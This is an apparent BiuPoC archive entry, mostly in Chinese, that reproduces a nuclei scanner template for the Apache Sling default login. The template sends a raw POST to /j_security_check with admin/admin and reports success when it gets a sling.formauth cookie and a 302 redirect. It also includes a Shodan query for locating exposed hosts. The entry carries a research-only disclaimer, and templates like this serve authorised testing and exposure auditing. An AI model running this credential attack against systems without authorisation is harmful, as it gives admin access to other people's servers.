---
title: 'apache-sling-default-login: Apache Sling - Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Sling
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-sling-default-login.yaml
biupoc_url: https://poc.biu.life/ti/143xfG4LUjXZy9kGrZC_nlptgoNa7tkphlgA8PKzxoxEa56mMx4qcvHGOU_lybMGNxziqcAD8jb1PNuVywBODFYr_qs
references:
- https://s4e.io/tools/apache-sling-default-login-scanner
- https://pentest-tools.com/vulnerabilities-exploits/apache-sling-default-login_29125
- https://github.com/projectdiscovery/nuclei-templates/pull/15815
- https://sling.apache.org/documentation/the-sling-engine/authentication/authentication-authenticationhandler/form-based-authenticationhandler.html
- https://sling.apache.org/documentation/getting-started/discover-sling-in-15-minutes.html
- https://github.com/apache/sling-org-apache-sling-app-cms/blob/master/docs/quickstart.md
- https://www.xicojunior.com/blog/2016/06/25/simple-form-login-page-with-apache-sling/
- https://stackoverflow.com/questions/68080050/change-the-apache-sling-default-username-password-before-deploy-it
- https://sling.apache.org/documentation/the-sling-engine/sling-properties.html
- https://sling.apache.org/documentation/the-sling-engine/service-authentication.html
---

# apache-sling-default-login: Apache Sling - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/143xfG4LUjXZy9kGrZC_nlptgoNa7tkphlgA8PKzxoxEa56mMx4qcvHGOU_lybMGNxziqcAD8jb1PNuVywBODFYr_qs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Sling
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

Apache Sling default login was discovered.

## PoC

```yaml
id: apache-sling-default-login

info:
  name: Apache Sling - Default Login
  author: icarot
  severity: high
  description: |
    Apache Sling default login was discovered.
  reference:
    - https://github.com/apache/sling
  metadata:
    max-request: 1
    vendor: apache
    product: sling
    shodan-query: title:"Apache Sling"
  tags: apache,sling,default-login

variables:
  username: admin
  password: admin

http:
  - raw:
      - |
        POST /j_security_check HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryBCQeiTztQvBDyNxA

        ------WebKitFormBoundaryBCQeiTztQvBDyNxA
        Content-Disposition: form-data; name="_charset_"

        UTF-8
        ------WebKitFormBoundaryBCQeiTztQvBDyNxA
        Content-Disposition: form-data; name="resource"

        /
        ------WebKitFormBoundaryBCQeiTztQvBDyNxA
        Content-Disposition: form-data; name="j_username"

        {{username}}
        ------WebKitFormBoundaryBCQeiTztQvBDyNxA
        Content-Disposition: form-data; name="j_password"

        {{password}}
        ------WebKitFormBoundaryBCQeiTztQvBDyNxA--

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - "Set-Cookie: sling.formauth"

      - type: status
        status:
          - 302
# digest: 4a0a00473045022062cdb45050a54357d0ff473097d7aa210e7df79086c4e0a93d28ab1ebc50edc7022100a08ed74e1a188f413a4b6dc9cb626a0045dac2cf07601136b239200d7aaeac51:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_apache-sling-default-login-apache-sling-default-login.yaml`](../../pocs/2026/2026_apache-sling-default-login-apache-sling-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-sling-default-login.yaml
- https://s4e.io/tools/apache-sling-default-login-scanner
- https://pentest-tools.com/vulnerabilities-exploits/apache-sling-default-login_29125
- https://github.com/projectdiscovery/nuclei-templates/pull/15815
- https://sling.apache.org/documentation/the-sling-engine/authentication/authentication-authenticationhandler/form-based-authenticationhandler.html
- https://sling.apache.org/documentation/getting-started/discover-sling-in-15-minutes.html
- https://github.com/apache/sling-org-apache-sling-app-cms/blob/master/docs/quickstart.md
- https://www.xicojunior.com/blog/2016/06/25/simple-form-login-page-with-apache-sling/
- https://stackoverflow.com/questions/68080050/change-the-apache-sling-default-username-password-before-deploy-it
- https://sling.apache.org/documentation/the-sling-engine/sling-properties.html
- https://sling.apache.org/documentation/the-sling-engine/service-authentication.html
